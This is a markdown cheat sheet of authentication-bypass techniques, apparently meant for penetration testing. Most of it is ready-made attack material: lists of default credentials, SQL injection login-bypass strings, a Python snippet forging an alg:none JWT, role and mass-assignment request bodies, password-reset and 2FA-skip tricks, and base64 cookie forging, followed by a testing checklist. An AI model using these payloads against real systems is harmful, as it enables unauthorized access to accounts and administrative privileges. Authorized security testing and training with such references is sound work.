# 🔑 Authentication Bypass

## Overview

Authentication bypass techniques allow attackers to access protected resources or gain elevated privileges without knowing valid credentials.

---

## Default Credentials

Always test these first:

```
admin:admin
admin:password
admin:123456
admin:admin123
root:root
root:toor
admin:
test:test
guest:guest
user:user
administrator:administrator

# Service-specific defaults
# WordPress: admin:password
# Cisco: admin:cisco
# Tomcat: admin:s3cret, tomcat:tomcat, tomcat:s3cret
# Jenkins: admin:password
# phpMyAdmin: root:  (empty password)
# MongoDB: (no auth by default)
# MySQL: root:  (check)
```

---

## SQL Injection Authentication Bypass

```sql
' OR '1'='1
' OR 1=1--
admin'--
' OR 'x'='x
') OR ('1'='1
" OR "1"="1
admin') -- -
' OR 1-- -
```

---

## Parameter Manipulation

```
# Change role in request
{"username":"user","password":"pass","role":"admin"}

# Skip authentication step
POST /login → success → redirect to /profile
# Try directly accessing /admin or /dashboard

# Send empty auth token
Authorization: Bearer
Authorization: Bearer null
Authorization: Bearer undefined
Authorization: Bearer 0

# Remove auth header entirely (some routes have misconfigured middleware)
```

---

## JWT Algorithm Manipulation

```python
# alg: none attack
import base64, json

header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip("=")
payload = base64.b64encode(json.dumps({"user":"admin","role":"admin"}).encode()).decode().rstrip("=")
token = f"{header}.{payload}."
```

---

## Response Manipulation

```
# Original failed login response:
HTTP/1.1 401 Unauthorized
{"success": false, "message": "Invalid credentials"}

# Intercept and modify:
HTTP/1.1 200 OK
{"success": true, "token": "FORGED"}

# Also try changing:
# "authenticated": false → true
# "role": "user" → "admin"
```

---

## Password Reset Bypass

```
# Old token still valid
# Use another user's token
# Brute-force short/numeric tokens

# Manipulate reset endpoint
POST /reset-password
{"token": "123456", "password": "newpass"}
# Try: {"token": "", "password": "newpass"}
# Try: {"token": null, "password": "newpass"}
# Try: {"token": "0", "password": "newpass"}
```

---

## Multi-Step Authentication Bypass

```
# Skip 2FA step
1. POST /login → success, redirects to /2fa
2. Instead of /2fa, directly access /dashboard  ← skip 2FA!

# Reuse old 2FA code
# Brute force 6-digit OTP (000000–999999) if no rate limit
# Use the backup code observation
```

---

## Mass Assignment to Admin

```json
PUT /api/user/profile
{
  "name": "New Name",
  "role": "admin",
  "is_admin": true,
  "permission_level": 9999
}
```

---

## Cookie Tampering

```
# Decode cookie value
echo "dXNlcjo0Mg==" | base64 -d   → user:42

# Modify
echo "admin:1" | base64           → YWRtaW46MQ==

# Set cookie
Cookie: session=YWRtaW46MQ==
```

---

## Checklist

- [ ] Test default credentials for the technology stack
- [ ] Test SQLi bypass in login form
- [ ] Try JWT alg:none and RS256→HS256 confusion
- [ ] Intercept login response and modify `success: false` to `true`
- [ ] Try accessing protected routes directly without logging in
- [ ] Test password reset token brute-force/reuse
- [ ] Test 2FA step-skip (goto dashboard directly after login step)
- [ ] Check for mass assignment in user profile update
- [ ] Decode and manipulate cookie values

---

## References

- [HackTricks - Broken Authentication](https://book.hacktricks.xyz/pentesting-web/authentication-bypass)
- [PayloadsAllTheThings - Authentication Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Authentication%20Bypass)
- [PortSwigger Authentication Labs](https://portswigger.net/web-security/authentication)
